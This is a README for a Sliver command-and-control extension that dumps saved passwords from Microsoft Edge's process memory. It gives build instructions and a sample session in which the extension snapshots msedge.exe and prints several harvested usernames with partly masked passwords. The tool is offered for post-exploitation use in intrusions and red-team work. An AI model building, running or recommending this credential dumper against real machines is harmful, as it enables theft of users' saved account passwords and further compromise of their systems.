A Sliver extension of "PathBeta" from Dragkob's [EdgeSnapper](https://github.com/Dragkob/EdgeSnapper), which is inspired by [EdgeSavedPasswordsDumper](https://github.com/L1v1ng0ffTh3L4N/EdgeSavedPasswordsDumper).

Since the application is mixing cout/wcout/cerr and we need to capture the streams individually, the output ordering is a bit weird. But it works fine.

## Usage
Note: If you run into a missing "processsnapshot.h" you may need a newer mingw than your distro supplies (maybe?).

This should work:
```
$ docker run -it --rm -v $(pwd):/data kalilinux/kali-rolling

# apt update && apt install -y build-essential mingw-w64 mingw-w64-x86-64-dev mingw-w64-i686-dev
# cd /data
# make
```

## Example
```
[127.0.0.1] sliver (MOTIONLESS_RANGE) > edgesnapper 

[*] Successfully executed edgesnapper
[*] Got output:
------------------------------------------
Username/eMail: jmorris
Password:       J[**]3
------------------------------------------
Username/eMail: jmorris
Password:       1[**]@
------------------------------------------
Username/eMail: svc_vdi
Password:       V[**]1
------------------------------------------
Username/eMail: jmorris
Password:       F[**]5
------------------------------------------
Username/eMail: sburns
Password:       8[**]4

[*] Task complete.
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 4256

[*] Creating handle to process 4256
[+] Handle to process acquired!

[*] Attempting Process Snapshot... 
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
```
